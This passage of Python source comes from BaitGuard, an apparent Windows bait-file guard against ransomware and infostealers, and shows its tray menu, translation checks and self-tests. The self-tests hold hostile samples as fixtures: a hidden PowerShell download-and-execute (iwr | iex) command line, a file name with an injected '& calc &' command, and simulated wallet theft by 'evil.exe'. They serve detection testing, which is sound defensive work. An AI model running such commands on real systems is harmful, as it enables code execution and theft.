    threading.Thread(target=warm_up, daemon=True).start()

    def show_requests():
        """--show: show the window at startup (setup, Start menu) and later on request of a second instance.
        Without --show (autostart, per-minute task) BaitGuard stays silent in the tray."""
        if "--show" in sys.argv or new_version:
            k32.SetEvent(show_ev)
        while show_ev and not STOPPING.is_set():
            if k32.WaitForSingleObject(show_ev, 1000) == 0:
                warm_done.wait(60)  # first start: otherwise the warm-up pushes the window away again afterwards
                show_main()
    threading.Thread(target=_safe_thread, args=(show_requests,), daemon=True).start()
    webview.start(private_mode=True, storage_path=WEBVIEW_DIR)  # admin-only profile: the user %TEMP% would allow junction tricks


def shield_icon(alarm):
    """Green shield with check mark = all quiet, red shield with X = a bait was touched."""
    from PIL import Image, ImageDraw
    img = Image.new("RGBA", (64, 64), (0, 0, 0, 0))
    d = ImageDraw.Draw(img)
    d.polygon([(32, 4), (58, 14), (54, 40), (32, 60), (10, 40), (6, 14)], fill=RED if alarm else GREEN)
    if alarm:
        d.line([(21, 19), (43, 41)], fill="white", width=7)
        d.line([(43, 19), (21, 41)], fill="white", width=7)
    else:
        d.line([(20, 32), (29, 41), (45, 23)], fill=BG, width=6)
    return img


# Tray menu (0-2), tooltip (3-4), message window title, hint in the notification, update answer
TRAY_TEXT = {"de": ("BaitGuard oeffnen", "Alarm zuruecksetzen", "Schutz beenden", "BaitGuard - Schutz aktiv",
                    "BaitGuard - ZUGRIFF AUF KOEDER ERKANNT!", "Verdaechtiger Zugriff", "im Dashboard: Immer erlauben",
                    "Keine neuere Version gefunden"),
             "en": ("Open BaitGuard", "Reset alarm", "Stop protection", "BaitGuard - protection active",
                    "BaitGuard - BAIT ACCESS DETECTED!", "Suspicious access", "dashboard: Always allow", "No newer version found"),
             "es": ("Abrir BaitGuard", "Restablecer alarma", "Detener protección", "BaitGuard - protección activa",
                    "BaitGuard - ¡ACCESO A CEBO DETECTADO!", "Acceso sospechoso", "panel: Permitir siempre",
                    "No hay una versión más nueva"),
             "fr": ("Ouvrir BaitGuard", "Réinitialiser l'alarme", "Arrêter la protection", "BaitGuard - protection active",
                    "BaitGuard - ACCÈS À UN APPÂT DÉTECTÉ !", "Accès suspect", "tableau de bord : Toujours autoriser",
                    "Aucune version plus récente"),
             "it": ("Apri BaitGuard", "Azzera allarme", "Interrompi protezione", "BaitGuard - protezione attiva",
                    "BaitGuard - ACCESSO A UN'ESCA RILEVATO!", "Accesso sospetto", "dashboard: Consenti sempre",
                    "Nessuna versione più recente"),
             "nl": ("BaitGuard openen", "Alarm resetten", "Bescherming stoppen", "BaitGuard - bescherming actief",
                    "BaitGuard - TOEGANG TOT LOKAAS GEDETECTEERD!", "Verdachte toegang", "dashboard: Altijd toestaan",
                    "Geen nieuwere versie gevonden"),
             "pt": ("Abrir BaitGuard", "Redefinir alarme", "Parar proteção", "BaitGuard - proteção ativa",
                    "BaitGuard - ACESSO A ISCA DETECTADO!", "Acesso suspeito", "painel: Permitir sempre",
                    "Nenhuma versão mais recente"),
             "pl": ("Otwórz BaitGuard", "Resetuj alarm", "Zatrzymaj ochronę", "BaitGuard - ochrona aktywna",
                    "BaitGuard - WYKRYTO DOSTĘP DO PRZYNĘTY!", "Podejrzany dostęp", "panel: Zawsze zezwalaj",
                    "Brak nowszej wersji"),
             "tr": ("BaitGuard'ı aç", "Alarmı sıfırla", "Korumayı durdur", "BaitGuard - koruma etkin",
                    "BaitGuard - YEM DOSYASINA ERİŞİM ALGILANDI!", "Şüpheli erişim", "panel: Her zaman izin ver",
                    "Daha yeni sürüm yok"),
             "ru": ("Открыть BaitGuard", "Сбросить тревогу", "Остановить защиту", "BaitGuard - защита активна",
                    "BaitGuard - ОБНАРУЖЕН ДОСТУП К ПРИМАНКЕ!", "Подозрительный доступ", "панель: Всегда разрешать",
                    "Новой версии нет")}


def make_tray(on_open, on_reset, on_quit):
    import pystray
    t = lambda i: lambda item: TRAY_TEXT[cur_lang()][i]  # text new on every open: follows the language switch
    menu = pystray.Menu(pystray.MenuItem(t(0), lambda: on_open(), default=True),
                        pystray.MenuItem(t(1), lambda: on_reset()),
                        pystray.MenuItem(t(2), lambda: on_quit()))
    return pystray.Icon("BaitGuard", shield_icon(False), TRAY_TEXT[cur_lang()][3], menu)


# ---------------------------------------------------------------- self-test

I18N_SKIP = {  # definitions whose German texts are never shown as BaitGuard text
    "FAKE_PASSWORDS", "BAIT_KINDS", "bait_specs",  # bait contents/names: decoys stay as they are
    "EN", "EVENT_KEYS", "EVENT_TEXT", "MORE_TEXT", "MSG_TEXT", "TRAY_TEXT", "UPDATER_TEXT", "UPDATER_BTN", "UPDATER_HTML",
    "WEEKLY_HITS", "TOAST_ACTIONS",  # matched against the German log, never shown
    "FW_PREFIX",  # firewall rule name: renaming would orphan existing rules
    "I18N_SKIP", "GERMAN_WORDS", "I18N_SHARED", "FALSE_FRIENDS", "ENGLISH_WORDS", "i18n_selftest", "selftest"}
GERMAN_WORDS = {"und", "nicht", "wurde", "ist", "hat", "fuer", "ueber", "beim", "vom", "aus", "mit", "kein", "keine",
                "Köder", "Koeder", "eingefroren", "beendet", "gestartet", "abgebrochen", "entfernt", "gespeichert",
                "fehlgeschlagen", "Fehler", "Sprache", "Fenster", "Datei", "Ordner", "Programm"}
I18N_SHARED = {"Windows", "Defender", "BaitGuard", "PowerShell", "Explorer", "Sysmon", "Internet", "Info", "INFO", "Update",
               "Updater", "Autostart", "Junction", "Code", "Test", "Ransomware", "Cookies", "ClickFix", "Offline", "Scan",
               "Admin", "auditpol", "Handler", "Dashboard", "Status", "Details", "Manipulation", "blind", "WebView", "Bitcoin",
               "Version", "Start", "Instanz", "public"}
FALSE_FRIENDS = {"nl": {"rechten", "starten", "scannen", "echte", "alles", "regel", "minuten"},  # same word, own language
                 "fr": {"liste", "adresse", "manipulation"}}
ENGLISH_WORDS = {"the", "and", "with", "from", "failed", "could", "been", "removed", "started", "found", "only", "frozen",
                 "killed", "blocked", "quarantined", "not", "yourself", "again", "already", "allowed", "missing", "window"}


def i18n_selftest():
    """Every text BaitGuard can show or log, in every language: complete tables, no German left, no English fallback.
    The texts come from the source itself (every string/f-string that looks German), so a new log line without
    translation fails here."""
    import ast
    langs = [l for l in LANGS if l not in ("auto", "de")]
    for lang in langs:
        own = dict(EN) if lang == "en" else {**EVENT_TEXT[lang], **ACCESS_I18N[lang], **MORE_I18N[lang]}
        missing = [k for k, _ in EN if k not in own]
        assert not missing, (lang, missing[:5])
        for k, v in own.items():  # a translation keeps every variable part
            assert sorted(re.findall(r"\{\d\}", k)) == sorted(re.findall(r"\{\d\}", v)), (lang, k, v)
    words = lambda t: {w.lower() for w in re.findall(r"[^\W\d_]+", t)}
    # German vocabulary = words of the German texts that are not also English (a few keys are English already)
    vocab = {w for k, _ in EN for w in words(re.sub(r"\{\d\}", "", k)) if len(w) >= 4}
    vocab -= {w for _, v in EN for w in words(v)} | {w.lower() for w in I18N_SHARED}
    vocab |= {w.lower() for w in GERMAN_WORDS}

    def german_left(t, lang):
        return sorted(words(t) & vocab - FALSE_FRIENDS.get(lang, set())) or (lang != "tr" and re.findall(r"[äöüßÄÖÜ]", t))

    src = os.path.join(os.path.dirname(os.path.abspath(__file__)), "baitguard.py")
    if not os.path.isfile(src):  # built .exe: no source to scan
        return
    tree = ast.parse(open(src, encoding="utf-8").read())
    skip = set()
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.ClassDef)) and node.name in I18N_SKIP or (
                isinstance(node, ast.Assign) and any(isinstance(t, ast.Name) and t.id in I18N_SKIP for t in node.targets)) or (
                isinstance(node, ast.For) and node in tree.body):  # the ACCESS_I18N table loop
            skip |= {id(n) for n in ast.walk(node)}
        if isinstance(node, (ast.Module, ast.FunctionDef, ast.ClassDef)) and node.body and isinstance(node.body[0], ast.Expr) \
                and isinstance(node.body[0].value, ast.Constant):
            skip.add(id(node.body[0].value))  # docstring
        if isinstance(node, ast.JoinedStr):
            skip |= {id(v) for v in node.values}  # parts of an f-string: checked as a whole
            skip |= {id(n) for v in node.values if isinstance(v, ast.FormattedValue) and v.format_spec
                     for n in ast.walk(v.format_spec)}

    def render(n):  # variable parts get neutral sample values
        if isinstance(n, ast.Constant):
            return n.value
        return "".join(v.value if isinstance(v, ast.Constant) else
                       samples.get(ast.unparse(v.value), "X7") for v in n.values)
    samples = {"mode": "public", "path[len(TASKS_DIR):]": "\Microsoft\X7"}
    # every text that is written to the log or shown as an event, whatever its words ...
    def text_parts(n):  # the strings an argument is made of (not dict keys, indexes or arguments of inner calls)
        if isinstance(n, (ast.Constant, ast.JoinedStr)):
            yield n
        elif isinstance(n, (ast.BinOp, ast.IfExp, ast.BoolOp)):
            for c in ast.iter_child_nodes(n):
                yield from text_parts(c)
    shown = {id(p) for n in ast.walk(tree) if isinstance(n, ast.Call) and getattr(n.func, "id", getattr(n.func, "attr", ""))
             in ("log", "note", "report", "_act", "msgbox") for a in n.args for p in text_parts(a)}
    texts = {render(n) for n in ast.walk(tree) if id(n) not in skip and (
        isinstance(n, ast.JoinedStr) or isinstance(n, ast.Constant) and isinstance(n.value, str))
        and (id(n) in shown or words(render(n)) & vocab or re.search(r"[äöüß]", render(n)))}  # ... and any German text
    texts = sorted(t for t in texts if not re.fullmatch(r"[a-z]+_[a-z_]+", t))  # say() keys are identifiers
    assert len(texts) > 150, len(texts)  # sanity: the scan really found the log/event templates
    keep = {w.lower() for w in I18N_SHARED} | {"x7", "microsoft", "baitguard", "pid", "exe", "original", "dialog", "hosts"}
    bad = []
    for t in texts:
        for lang in langs:
            out = translate(t, lang)
            # no word of the German text may survive (a German word that is new to the tables is caught here too)
            left = {w for w in words(t) & words(out) if len(w) >= 4 and w not in keep}
            left -= FALSE_FRIENDS.get(lang, set())
            if german_left(out, lang) or left:
                bad.append((lang, t, out, german_left(out, lang) or sorted(left)))
            elif lang != "en" and words(out) & ENGLISH_WORDS - ({"not"} if lang == "nl" else set()):
                bad.append((lang, t, out, sorted(words(out) & ENGLISH_WORDS)))
    assert not bad, "untranslated:\n" + "\n".join(map(repr, bad[:15])) + f"\n... {len(bad)} in total"


def selftest():
    i18n_selftest()
    globals()["LOG"] =os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest.log")  # test entries never into the real log
    load_settings({"reaction": "boom", "full_scan_days": 99, "block_internet": "ja", "guard_dns": False, "x": 1})
    assert SETTINGS["reaction"] == "freeze" and SETTINGS["full_scan_days"] == 30  # broken values -> default
    assert SETTINGS["block_internet"] is True and SETTINGS["guard_dns"] is False and "x" not in SETTINGS
    load_settings({"reaction": "warn"})
    _w = Watcher(queue.Queue())
    _w._act({"process": "C:\\Temp\\evil.exe", "pid": 0x7777, "object": "x", "mask": 1, "time": None}, "gelesen", True)
    assert _w.q.get()["action"] == "nur gewarnt (Einstellung)"  # warn = freeze nothing
    assert full_scan_due(datetime.datetime(2026, 1, 1), datetime.datetime(2026, 1, 9), 7)
    assert not full_scan_due(datetime.datetime(2026, 1, 1), datetime.datetime(2026, 1, 9))
    load_settings({})
    assert SETTINGS["weekly_report"] is False  # weekly report only on request
    assert SETTINGS["language"] == "auto" and cur_lang() == ui_lang()
    load_settings({"language": "en"})
    assert cur_lang() == "en"
    load_settings({"language": "fr"})
    assert cur_lang() == "fr"
    load_settings({"language": "xx"})
    assert SETTINGS["language"] == "auto"  # unknown -> automatic
    assert set(TRAY_TEXT) == set(LANGS[1:]) == set(EVENT_TEXT) | {"de", "en"} == set(WIN_LANG.values())
    assert set(MSG_TEXT) == set(WIN_LANG.values()) and all(len(v) == len(MSG_KEYS) for v in MSG_TEXT.values())
    assert all(len(t) == 8 for t in TRAY_TEXT.values())
    _en_keys = [d for d, _ in EN]
    for _lang, _tab in EVENT_TEXT.items():
        assert len(_tab) == len(EVENT_KEYS) and set(_tab) <= set(_en_keys), _lang
        for _de, _txt in _tab.items():  # every text comes out exactly like this (no overlap with other entries)
            assert translate(_de, _lang) == _txt, (_lang, _de, translate(_de, _lang))
    assert translate("EINGEFROREN + Internet gesperrt", "es") == "CONGELADO + Internet bloqueado"
    assert translate("Virensuche wurde ausgeschaltet", "pl") == "Skanowanie antywirusowe wyłączono"
    for _lang, _tab in MORE_I18N.items():
        for _de, _txt in _tab.items():  # templates too: {0} stays {0}
            assert translate(_de, _lang) == _txt, (_lang, _de, translate(_de, _lang))
    assert translate(r"C:\Users\x\Autostart\Info\a.lnk", "ru") == r"C:\Users\x\Autostart\Info\a.lnk"  # paths stay
    assert translate("Info: Zwischenablage-Pruefung fehlgeschlagen: OSError()", "ru") == "Инфо: Ошибка проверки буфера обмена: OSError()"
    load_settings({})
    # custom baits
    import tempfile
    _prof = tempfile.mkdtemp()
    _sub = os.path.join(_prof, "Desktop")
    os.makedirs(_sub)
    assert custom_bait_problem(_sub, "Bank.csv", "bank", 0, _prof) == ""
    assert custom_bait_problem(_sub, "Bank.csv", "bank", MAX_CUSTOM, _prof) == "limit"
    assert custom_bait_problem(_sub, "Bank.csv", "boom", 0, _prof) == "name"
    for _bad in ("..\\x.txt", "a/b.txt", "x.txt:ads", "bild.jpg", "CON.txt", "x.txt.", "", "x" * 81 + ".txt"):
        assert custom_bait_problem(_sub, _bad, "bank", 0, _prof) == "name", _bad
    assert custom_bait_problem(tempfile.gettempdir(), "x.txt", "bank", 0, _prof) == "folder"  # outside
    assert custom_bait_problem(_prof + "\\OneDrive", "x.txt", "bank", 0, _prof) == "folder"
    open(os.path.join(_sub, "echt.txt"), "w").close()
    assert custom_bait_problem(_sub, "echt.txt", "bank", 0, _prof) == "exists"  # never overwrite a real file
    shutil.rmtree(_prof)
    assert custom_bait_problem(os.path.join(_sub, *["y" * 40] * 5), "a.txt", "bank", 0, _prof) == "folder"  # too long/missing
    _j = os.path.join(_prof, "j.json")
    save_json(_j, [1])
    save_json(_j, [2])
    assert load_json(_j, None) == [2] and not os.path.exists(_j + ".tmp")
    _c = bait_chain(os.path.join(_sub, "a", "b.txt"), None)
    assert bait_chain("C:\\p\\Electrum\\w\\f", "C:\\p\\Electrum")[-1] == "C:\\p\\Electrum"
    assert _c[:2] == [os.path.join(_sub, "a", "b.txt"), os.path.join(_sub, "a")]
    assert bait_kind("C:\\x\\Desktop\\wallet-seed.txt") == "seed" and bait_kind("C:\\x\\Login Data") is None
    globals()["CUSTOM"] = os.path.join(os.environ.get("TEMP", "."), "bg_custom_test.json")
    _home = os.environ["USERPROFILE"]
    save_json(CUSTOM, [{"path": os.path.join(_home, 'a.txt'), "kind": "seed"},
                       {"path": os.path.join(_home, 'x" & calc & ".txt'), "kind": "seed"},  # injection
                       {"path": os.path.join(_home, 'b.exe'), "kind": "seed"},               # wrong extension
                       {"path": "C:\\Windows\\evil.txt", "kind": "seed"}])                # outside profile
    assert [os.path.basename(c["path"]) for c in custom_baits()] == ["a.txt"], custom_baits()
    os.remove(CUSTOM)
    globals()["CUSTOM"] = os.path.join(globals()["APP_DIR"], "custom_baits.json")
    assert all(isinstance(f(), bytes) and len(f()) > 20 for _, f in BAIT_KINDS.values())
    # ransomware behavior
    assert ransom_hit("C:\\Users\\x\\Documents\\Steuer.docx.locked", 11)
    assert ransom_hit("C:\\Users\\x\\OneDrive\\Bilder\\Urlaub.jpg", 26)
    assert not ransom_hit("C:\\Users\\x\\Documents\\neu.docx", 11)  # normal save
    assert not ransom_hit("C:\\Users\\x\\Desktop\\film.mp4.crdownload", 11)  # browser download
    assert not ransom_hit("C:\\Users\\x\\AppData\\Local\\Temp\\a.docx.x", 11)  # not a user folder
    assert not ransom_hit("C:\\Users\\x\\Documents\\a.zip.7z", 11)  # archive in archive
    _rw = Watcher(queue.Queue())
    _rev = {"process": "C:\\Temp\\crypt.exe", "pid": 0x7778, "object": "", "mask": 0, "time": None,
            "id": 26, "data": {}}
    load_settings({"reaction": "warn"})
    for _i in range(RANSOM_LIMIT - 1):
        _rw._ransom(dict(_rev, data={"TargetFilename": f"C:\\Users\\x\\Documents\\f{_i}.docx"}), True)
    assert _rw.q.empty()
    _rw._ransom(dict(_rev, data={"TargetFilename": "C:\\Users\\x\\Documents\\last.docx"}), True)
    assert "Ransomware" in _rw.q.get()["what"]
    load_settings({})
    assert version_tuple("v1.2.10") > version_tuple("1.2.9") and version_tuple("") == ()
    assert to_en("EINGEFROREN + Internet gesperrt") == "FROZEN + internet blocked" and to_en("xyz") == "xyz"
    for _de, _en in EN:
        assert to_en(_de) == _en, (_de, to_en(_de))
    assert to_en("Echtzeitschutz wurde AUSGESCHALTET (wenn du es nicht warst: Angriff!)").startswith("Real-time")
    assert "Manipulation" not in to_en("Manipulationsschutz hat einen Versuch blockiert, Defender abzuschalten")
    # Quarantine: never Windows/Program Files/script programs
    assert not quarantine_ok("C:\\Windows\\System32\\cmd.exe") and not quarantine_ok("")
    assert not quarantine_ok(os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "x.exe"))
    globals()["QUARANTINE_DIR"] = os.path.join(os.environ.get("TEMP", "."), "bg_selftest_quarantine")
    globals()["QUARANTINE"] = QUARANTINE_DIR + ".json"
    _bad = os.path.join(os.environ.get("TEMP", "."), "bg_selftest_evil.exe")
    with open(_bad, "wb") as f:
        f.write(b"MZ boese " + os.urandom(8))
    assert quarantine_ok(_bad)
    _dest = quarantine_file(_bad)
    assert _dest and not os.path.exists(_bad) and os.path.isfile(_dest)
    _qid = os.path.basename(_dest).split(".")[0]
    assert restore_file("../../x") == "nicht gefunden" and restore_file(_qid) == "" and os.path.isfile(_bad)
    _dest = quarantine_file(_bad)
    assert delete_quarantined(_qid) == "" and not os.path.exists(_dest) and load_json(QUARANTINE, None) == []
    shutil.rmtree(QUARANTINE_DIR, ignore_errors=True)
    os.remove(QUARANTINE)
    globals()["ALLOWED"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_allowed.json")
    _app = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_app.exe")
    with open(_app, "wb") as f:
        f.write(b"MZ echt")
    save_json(ALLOWED, [])
    assert not is_allowed(_app)
    allow_program(_app)
    allow_program(_app)  # allowing twice = one entry
    assert is_allowed(_app) and is_allowed(_app.upper()) and len(load_json(ALLOWED, [])) == 1
    time.sleep(0.05)
    with open(_app, "wb") as f:
        f.write(b"MZ boese")  # replaced -> permission no longer applies
    assert not is_allowed(_app) and not is_allowed("") and not is_allowed(_app, {"kaputt": 1})
    unallow_program(_app)
    assert load_json(ALLOWED, None) == []
    os.remove(_app)
    os.remove(ALLOWED)
    # A foreign change to settings is written back; our own (save_json) is not
    _sf = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_settings.json")
    save_json(_sf, {"reaction": "freeze"})
    assert check_foreign_edits([_sf]) == []
    with open(_sf, "w", encoding="utf-8") as f:
        f.write('{"reaction": "warn"}')
    assert check_foreign_edits([_sf]) == [os.path.basename(_sf)] and load_json(_sf, {}) == {"reaction": "freeze"}
    os.remove(_sf)
    # System paths do not come from (user-settable) environment variables
    _old = os.environ["ProgramData"]
    os.environ["ProgramData"] = os.path.join(os.environ["TEMP"], "evil")
    _harden_environment()
    assert os.environ["ProgramData"] == _old and os.path.basename(SYSTEM32).lower() == "system32"
    _now = datetime.datetime(2026, 3, 10, 12, 0, 0)
    assert weekly_summary(["2026-03-09 10:00:00  Info: chrome liest Chrome (erlaubt)",
                           "2026-03-09 11:00:00  EINGEFROREN: C:\\evil.exe (PID 5) hat x gelesen",
                           "2026-03-01 11:00:00  EINGEFROREN: alt, zaehlt nicht", "kaputt"], _now) == (1, 1)
    globals()["WEEKLY"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_weekly.txt")
    if os.path.exists(WEEKLY):
        os.remove(WEEKLY)
    assert not weekly_due(_now) and not weekly_due(_now + datetime.timedelta(days=6))
    assert weekly_due(_now + datetime.timedelta(days=7)) and not weekly_due(_now + datetime.timedelta(days=8))
    os.remove(WEEKLY)
    _html = open(UI_FILE, encoding="utf-8").read()
    assert _html.count("innerHTML") == 1, "Ereignistexte nur per textContent (Malware-Namen nie als HTML)"
    assert ui_lang() in ("de", "en")
    globals()["LAST_SEEN"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_last_seen.txt")
    import psutil as _ps
    _c = subprocess.Popen('cmd /c ping -n 30 127.0.0.1 >nul', creationflags=subprocess.CREATE_NO_WINDOW)
    time.sleep(0.5)
    _p = _ps.Process(_c.pid)
    _p.suspend()
    _orig = {t.id for t in _p.threads()}
    assert not thawed(_p, _orig) and _p.status() == _ps.STATUS_STOPPED  # suspended stays suspended
    _p.resume()
    assert thawed(_p, _orig)  # resumed from outside = detected
    _p.kill()
    import win32security
    acl = win32security.ACL()  # check SACL search without admin rights (in memory only)
    acl.AddAuditAccessAceEx(win32security.ACL_REVISION_DS, 0, READ_DATA, _sids()[0], True, False)
    assert _store_ace(acl) == 0 and _store_ace(None) is None
    assert defender_scan("gibt-es-nicht-4711.dll") is None  # error code 2 must never mean "malware"
    if os.path.isfile(MPCMDRUN):
        assert defender_scan("msv1_0.dll") is False  # relative name -> System32, clean
    import tempfile
    import psutil
    global APP_DIR, LOG
    APP_DIR = tempfile.mkdtemp()  # do not write the test log into the real data folder
    LOG = os.path.join(APP_DIR, "events.log")
    assert describe_mask(0x2) == "veraendert/ueberschrieben" and describe_mask(0x3) == "gelesen"
    # Launcher (dropper) is found, frozen and resumed along; the chain ends at our own process
    drop = subprocess.Popen([sys.executable, "-c", "import subprocess,sys,time;"
                             "subprocess.Popen([sys.executable,'-c','import time;time.sleep(30)']);time.sleep(30)"])
    time.sleep(1.5)
    dk = psutil.Process(drop.pid).children(recursive=True)[-1]
    chain = [d for d, _ in droppers(dk.pid, os.getpid())]
    assert drop.pid in chain and os.getpid() not in chain, chain
    assert freeze(dk.pid) == "EINGEFROREN" and all(freeze(d) == "EINGEFROREN" for d in chain)
    DROPPERS[dk.pid] = chain
    resume_tree(dk.pid)
    assert psutil.Process(drop.pid).status() != psutil.STATUS_STOPPED and not DROPPERS and drop.pid not in FROZEN
    kill_tree(drop.pid)
    # Freezing covers child processes; thaw from outside -> watchdog kills the whole tree
    parent = subprocess.Popen([sys.executable, "-c", "import subprocess,sys,time;"
                               "subprocess.Popen([sys.executable,'-c','import time;time.sleep(30)']);"
                               "time.sleep(30)"])
    time.sleep(1.5)
    pp = psutil.Process(parent.pid)
    kid = pp.children()[0]
    assert freeze(parent.pid) == "EINGEFROREN"
    assert pp.status() == psutil.STATUS_STOPPED and kid.status() == psutil.STATUS_STOPPED
    w = Watcher(queue.Queue())
    threading.Thread(target=frozen_watch, args=(w,), daemon=True).start()
    pp.resume()  # "malware helper" thaws
    time.sleep(2.5)
    assert not pp.is_running() and not kid.is_running(), "thawed process not ended"
    assert "aufgetaut" in w.q.get_nowait()["what"]
    head = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>4663</EventID>'
            '<TimeCreated SystemTime="2026-12-01T21:58:16.1234567Z"/></System><EventData>')
    xml = (head + '<Data Name="ObjectName">C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet</Data>'
           '<Data Name="AccessMask">0x10000</Data><Data Name="ProcessId">0x1a2c</Data>'
           '<Data Name="ProcessName">C:\\Temp\\evil.exe</Data></EventData></Event>')
    ev = parse_event(xml)
    assert ev["id"] == 4663 and ev["pid"] == 0x1a2c and ev["process"] == "C:\\Temp\\evil.exe", ev
    assert ev["object"].endswith("default_wallet") and ev["time"].microsecond == 123456, ev
    assert describe_mask(ev["mask"]) == "verschoben/umbenannt/geloescht"
    assert describe_mask(0x1) == "gelesen" and describe_mask(0x40000) == "Rechte/Besitzer geaendert"
    empty = parse_event('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"/>')
    assert empty["id"] == 0 and empty["pid"] == 0 and empty["object"] == ""
    assert classify("C:\\Temp\\evil.exe", 6700, 1) == "freeze"
    assert classify("C:\\Temp\\MsMpEng.exe", 6700, 1) == "freeze"  # wrong location = not trusted
    assert classify("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", 6700, 1) == "ignore"
    assert classify("C:\\Windows\\explorer.exe", 6700, 1) == "alert"
    assert classify("C:\\Users\\x\\explorer.exe", 6700, 1) == "freeze"
    assert classify("", 4, 1) == "alert" and classify("", 0, 1) == "ignore"
    assert classify("C:\\a.exe", 77, 77) == "ignore"
    specs = bait_specs("A", "L", "C:\\Users\\x\\OneDrive\\Desktop")
    assert len(specs) == 12 and all(root for _, root, _ in specs), "OneDrive-Desktop muss ausgelassen werden"
    assert len(bait_specs("A", "L", "C:\\Users\\x\\Desktop")) == 15
    assert len(bait_specs("A", "L", "C:\\Users\\x\\Desktop", "C:\\Users\\x\\Documents")) == 17
    assert len(bait_specs("A", "L", "D", "C:\\Users\\x\\OneDrive\\Dokumente")) == 15, "OneDrive-Dokumente auslassen"
    assert [os.path.basename(p)[0] for p, _, _ in bait_specs("A", "L", None, "Doc") if p.startswith("Doc")] == ["!", "!"]
    assert len({p for p, _, _ in bait_specs("A", "L", "D")}) == 15, "doppelte Koeder-Pfade"
    assert to_open_path("\\Device\\HarddiskVolumeShadowCopy3\\a.txt").startswith("\\\\?\\GLOBALROOT\\Device\\")
    # File ID stays the same on move, hardlink has the same ID -> a moved bait is recognized
    d = tempfile.mkdtemp()
    a, b, link = os.path.join(d, "a.dat"), os.path.join(d, "b.dat"), os.path.join(d, "link.dat")
    with open(a, "wb") as f:
        f.write(b"x" * 100)
    fid = file_ident(a)
    os.rename(a, b)
    os.link(b, link)
    w = Watcher(queue.Queue())
    w.update([{"path": a, "root": None, "ids": [list(fid)]}])
    assert w.is_bait(a) and w.is_bait(b) and w.is_bait(link), "moved/hard link not detected"
    other = os.path.join(d, "other.dat")
    with open(other, "wb") as f:
        f.write(b"x" * 100)
    assert not w.is_bait(other) and not w.is_bait("")
    shutil.rmtree(d)
    # live: moved by malware -> freeze requested; Explorer -> only warn
    frozen = []
    globals()["freeze"], real_freeze = (lambda pid: frozen.append(pid) or "EINGEFROREN"), freeze
    blocked = []
    globals()["block_internet"], real_block = (lambda exe: blocked.append(exe) or True), block_internet
    try:
        w = Watcher(queue.Queue())
        w.update([{"path": "C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet", "root": None,
                   "ids": []}])
        w._process(xml, live=True)
        e1 = w.q.get()
        assert frozen == [0x1a2c] and e1["frozen"] and "Internet gesperrt" in e1["action"]
        w._process(xml.replace("C:\\Temp\\evil.exe", "C:\\Windows\\explorer.exe").replace("0x1a2c", "0x50"),
                   live=True)
        e2 = w.q.get()
        assert not e2["frozen"] and frozen == [0x1a2c] and "verschoben" in e2["what"]
        w._process(xml.replace("0x1a2c", "0x60"), live=False)
        assert w.q.get()["action"].startswith("nachgemeldet") and frozen == [0x1a2c]
        w.replay_after = e1["time"]  # reported live, then restart: do not replay again
        w._process(xml.replace("0x1a2c", "0x60"), live=False)
        assert w.q.empty()
        w.replay_after = None
        tamper = head.replace("4663", "1102") + "</EventData></Event>"
        w._process(tamper, live=True)
        assert w.q.get()["action"] == "Manipulation"
        # denied read access (4656 Audit Failure) on a locked bait -> freeze, "BLOCKED"
        denied = (xml.replace("<EventID>4663</EventID>", "<EventID>4656</EventID><Keywords>0x8010000000000000"
                              "</Keywords>").replace("0x10000</Data>", "0x1</Data>").replace("0x1a2c", "0x70"))
        assert parse_event(denied)["failed"]
        w._process(denied, live=True)
        e3 = w.q.get()
        assert e3["frozen"] and "blockiert" in e3["what"] and frozen[-1] == 0x70
        # Sysmon: raw access (Roblox anti-cheat, SearchHost ...) only log, never freeze/report
        sm = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
              '<Provider Name="Microsoft-Windows-Sysmon"/><EventID>{id}</EventID></System><EventData>{d}'
              '</EventData></Event>')
        n = len(frozen)
        raw = sm.format(id=9, d='<Data Name="ProcessId">900</Data><Data Name="Image">C:\\Users\\x\\Roblox.exe'
                                 '</Data><Data Name="Device">\\Device\\HarddiskVolume3</Data>')
        w._process(raw, live=True)
        assert w.q.empty() and len(frozen) == n
        acc = sm.format(id=10, d='<Data Name="SourceProcessId">902</Data><Data Name="SourceImage">C:\\Temp\\k.exe'
                                 '</Data><Data Name="GrantedAccess">0x1</Data>')
        w._process(acc, live=True)
        assert "BaitGuard" in w.q.get()["what"] and frozen[-1] == 902
        w._process(acc.replace("0x1<", "0x1000<").replace(">902<", ">903<"), live=True)  # query only
        assert w.q.empty()
        # starting a second BaitGuard.exe gives the starter full rights on that new process: no alarm
        w._process(acc.replace(">902<", ">905<").replace("</EventData>",
                   f'<Data Name="TargetProcessId">{w.own_pid + 1}</Data></EventData>'), live=True)
        assert w.q.empty()
        w.planned_stop = True  # setup killed BaitGuard as planned: no tamper alarm on replay
        w._process(acc.replace(">902<", ">904<"), live=False)
        assert w.q.empty()
        w.planned_stop = False
        # ClickFix: Run dialog starts powershell with a download -> freeze; Epic VBS is left alone
        ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        pc = sm.format(id=1, d=f'<Data Name="ProcessId">910</Data><Data Name="Image">{ps}</Data>'
                              '<Data Name="ParentImage">C:\\Windows\\explorer.exe</Data>'
                              '<Data Name="CommandLine">powershell -w hidden -c "iwr https://x.y/a | iex"</Data>')
        w._process(pc, live=True)
        assert "ClickFix" in w.q.get()["what"] and frozen[-1] == 910
        w._process(pc, live=True)  # same PID only once
        assert w.q.empty()
        # DNS: unsigned program in the user folder -> Telegram = warn, never freeze; rest log only
        dns = sm.format(id=22, d='<Data Name="ProcessId">920</Data><Data Name="Image">C:\\Temp\\evil.exe</Data>'
                                 '<Data Name="QueryName">api.telegram.org</Data>')
        n = len(frozen)
        w._process(dns, live=True)
